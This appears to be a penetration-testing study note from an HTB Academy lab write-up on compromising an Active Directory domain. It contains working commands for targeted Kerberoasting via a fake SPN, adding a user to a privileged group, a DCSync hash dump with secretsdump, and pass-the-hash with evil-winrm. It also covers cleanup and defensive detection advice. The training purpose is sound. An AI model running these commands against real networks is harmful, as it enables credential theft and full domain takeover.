---
tags:
  - cpts
  - penetration-testing
  - active-directory-compromise
date: "{{DATE}}"
status: complete
difficulty: advanced

---
---
tags:
  - cpts
  - active-directory
  - acl-abuse
  - targeted-kerberoasting
  - dcsync
  - post-exploitation
date: "2026-08-14"
status: complete
difficulty: expert
---

# 👑 Active Directory Compromise

> [!ABSTRACT] Overview
> **Active Directory Compromise** represents the **final phase** of enterprise network penetration testing. This stage leverages advanced ACL abuse, such as **GenericWrite privileges** for **targeted Kerberoasting**, and exploits high-privilege group memberships (like **Server Admins**) to execute **DCSync attacks**, ultimately achieving **Domain Administrator access** through systematic privilege escalation and credential harvesting.

---

## 🔍 BloodHound Attack Path Analysis

> [!INFO] GenericWrite Privilege Discovery
> BloodHound reveals a critical attack path originating from a compromised SQL service account (`mssqladm`):
> - `mssqladm` has **GenericWrite** over the `ttimmons` user.
> - `ttimmons` has **GenericAll** over the `Server Admins` group.
> - `Server Admins` has **DCSync** rights (GetChanges/GetChangesAll) over the domain.

> [!CHECK] Attack Chain Visualization
> ```text
> mssqladm (GenericWrite) → ttimmons (GenericAll) → Server Admins → DCSync
> ```
> **BloodHound Query Results:**
> 1. `MSSQLADM@INLANEFREIGHT.LOCAL` → `GenericWrite` → `TTIMMONS@INLANEFREIGHT.LOCAL`
> 2. `TTIMMONS@INLANEFREIGHT.LOCAL` → `GenericAll` → `SERVER ADMINS@INLANEFREIGHT.LOCAL`
> 3. `SERVER ADMINS@INLANEFREIGHT.LOCAL` → `GetChanges/GetChangesAll` → `INLANEFREIGHT.LOCAL`

---

## 🎫 Targeted Kerberoasting Attack

> [!EXAMPLE] Step 1: Fake SPN Creation
> Because we have `GenericWrite` over `ttimmons`, we can assign a fake Service Principal Name (SPN) to this user, making them "Kerberoastable" even if they aren't a service account.
> ```powershell
> # PSCredential object creation for mssqladm
> $SecPassword = ConvertTo-SecureString 'DBAilfreight1!' -AsPlainText -Force
> $Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\mssqladm', $SecPassword)
> 
> # Fake SPN assignment using PowerView
> Set-DomainObject -credential $Cred -Identity ttimmons -SET @{serviceprincipalname='acmetesting/LEGIT'} -Verbose
> 
> # Verification:
> # [*] Setting 'serviceprincipalname' to 'acmetesting/LEGIT' for object 'ttimmons'
> ```

> [!EXAMPLE] Step 2: TGS Ticket Extraction & Cracking
> ```bash
> # Targeted Kerberoasting attack via Impacket (using proxychains for pivoting)
> proxychains GetUserSPNs.py -dc-ip 172.16.8.3 INLANEFREIGHT.LOCAL/mssqladm -request-user ttimmons
> 
> # TGS ticket captured:
> # $krb5tgs$23$*ttimmons$INLANEFREIGHT.LOCAL$INLANEFREIGHT.LOCAL/ttimmons*$[HASH_DATA]
> 
> # Hashcat TGS cracking (Mode 13100)
> hashcat -m 13100 ttimmons_tgs /usr/share/wordlists/rockyou.txt
> 
> # Successful crack: ttimmons:[CRACKED_PASSWORD]
> ```

---

## 🔺 Server Admins Group Escalation & DCSync

> [!EXAMPLE] Group Membership Manipulation
> Now that we have `ttimmons`'s cleartext password, we can use their `GenericAll` rights over the `Server Admins` group to add ourselves to it.
> ```powershell
> # PSCredential object for ttimmons
> $timpass = ConvertTo-SecureString '[CRACKED_PASSWORD]' -AsPlainText -Force
> $timcreds = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\ttimmons', $timpass)
> 
> # Server Admins group addition via PowerView
> $group = Convert-NameToSid "Server Admins"
> Add-DomainGroupMember -Identity $group -Members 'ttimmons' -Credential $timcreds -Verbose
> ```

> [!INFO] DCSync Privileges Inheritance
> By joining the **Server Admins** group, `ttimmons` inherits the following critical privileges over the `INLANEFREIGHT.LOCAL` domain:
> - **DS-Replication-Get-Changes**
> - **DS-Replication-Get-Changes-All**
> - **DCSync attack capability** (Complete domain credential access).

> [!EXAMPLE] NTDS Database Extraction & Pass-the-Hash
> ```bash
> # Complete domain credential dump using Impacket secretsdump
> proxychains secretsdump.py ttimmons@172.16.8.3 -just-dc-ntlm
> # Administrator:500:aad3b435b51404eeaad3b435b51404ee:[DOMAIN_ADMIN_HASH]
> 
> # Pass-the-Hash authentication to Domain Controller via Evil-WinRM
> proxychains evil-winrm -i 172.16.8.3 -u Administrator -H [DOMAIN_ADMIN_HASH]
> 
> # Verification:
> # *Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
> # inlanefreight\administrator
> ```

---

## 🎯 Post-Compromise & Cleanup

> [!CAUTION] Cleanup and Operational Security (OPSEC)
> Professional penetration testing requires reverting all changes made during the engagement to avoid leaving backdoors or disrupting business operations.
> ```powershell
> # 1. Remove fake SPN
> Set-DomainObject -credential $Cred -Identity ttimmons -Clear serviceprincipalname -Verbose
> 
> # 2. Remove user from Server Admins group
> Remove-DomainGroupMember -Identity "Server Admins" -Members 'ttimmons' -Credential $timcreds -Verbose
> ```
> **Documentation Requirements:**
> - Log all fake SPN creations and removals.
> - Document all group membership modifications.
> - Record any password changes performed.

---

## 🏆 Complete Attack Chain & Findings Summary

> [!TLDR] External → Domain Admin Path
> **Phase 1: External Reconnaissance** (Nmap, DNS AXFR, Subdomains)
> **Phase 2: Initial Foothold** (Web App RCE, Command Injection)
> **Phase 3: Persistence & PrivEsc** (Audit logs, SSH, GTFOBins)
> **Phase 4: Internal Recon** (SSH pivoting, NFS exploitation)
> **Phase 5: Lateral Movement** (DNN Admin, PrintSpoofer, SYSTEM)
> **Phase 6: AD Compromise** (BloodHound, GenericWrite, Targeted Kerberoasting, DCSync)

> [!CHECK] Comprehensive Findings Summary
> **Critical/High Risk:**
> 1. Unrestricted File Upload / Command Injection → RCE.
> 2. Insecure File Shares (NFS/SMB) → Credential exposure.
> 3. Weak AD Passwords → Domain compromise via Kerberoasting/Spraying.
> 4. Excessive AD Group Privileges / GenericWrite ACL Misconfiguration.
> 5. DCSync Privileges granted to non-DA groups.
> 
> **Medium Risk:** HTTP Verb Tampering, IDOR, Kerberoastable Service Accounts.
> **Informational:** Abandoned Test Apps, Legacy Credentials in Scripts, Passwords in AD Descriptions.

---

## 🎯 HTB Academy Lab Solutions

> [!SUCCESS] Lab 1: Targeted Kerberoasting
> 1. **BloodHound analysis:** Identify `GenericWrite` from `mssqladm` to `ttimmons`.
> 2. **PSCredential creation:** Authenticate as `mssqladm`.
> 3. **Fake SPN assignment:** Set `serviceprincipalname` to `acmetesting/LEGIT`.
> 4. **TGS ticket extraction:** Use `GetUserSPNs.py -request-user ttimmons`.
> 5. **Password cracking:** Hashcat successfully cracks the TGS hash.

> [!SUCCESS] Lab 2: Domain Controller Access
> 6. **Group membership addition:** Add `ttimmons` to `Server Admins` using `GenericAll`.
> 7. **DCSync privilege inheritance:** Verify `GetChanges/GetChangesAll` rights.
> 8. **NTDS database dump:** Execute `secretsdump.py` to extract the `Administrator` NT hash.
> 9. **DC authentication:** Use Pass-the-Hash via `evil-winrm` to access the Domain Controller.
> 10. **Flag retrieval:** Read the flag from the Administrator's Desktop.

---

## 🛡️ Defensive Recommendations

> [!CAUTION] Active Directory & Network Hardening
> **Privilege & Identity Management:**
> - Implement **Least Privilege** principles; avoid nested high-privilege groups.
> - Conduct regular **ACL audits** (using BloodHound/PingCastle) to remove dangerous edges like `GenericWrite` or `GenericAll`.
> - Implement **Privileged Access Management (PAM)** and Tiered Administration.
> 
> **Authentication Security:**
> - Deploy strong, length-based password policies (15+ characters) to defeat Kerberoasting.
> - Implement **Multi-Factor Authentication (MFA)** for all remote and privileged access.
> - Monitor Event ID **4769** (Kerberos TGS Requests) for anomalous encryption types (e.g., RC4).
> 
> **Monitoring and Detection:**
> - Alert on Event ID **4662** (Directory Service Access) with replication GUIDs to detect DCSync attacks.
> - Implement **Honeypot accounts** (users with SPNs that never authenticate) to detect Kerberoasting.
> - Deploy advanced EDR/SIEM solutions to track lateral movement and LSASS access.

---

## 🔑 Key Takeaways

> [!TLDR] Summary of Mastery
> - **ACL Abuse is King:** Modern AD environments are rarely compromised via brute force; they are compromised via misconfigured ACLs (GenericWrite, GenericAll, WriteDacl).
> - **Targeted Kerberoasting:** If a user isn't Kerberoastable, `GenericWrite` allows you to make them one by assigning a fake SPN.
> - **DCSync is the Endgame:** Any group or user with `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` effectively has Domain Admin rights.
> - **Professionalism:** Always clean up your artifacts (fake SPNs, group additions, backdoors) and document the exact attack path for the client's remediation team.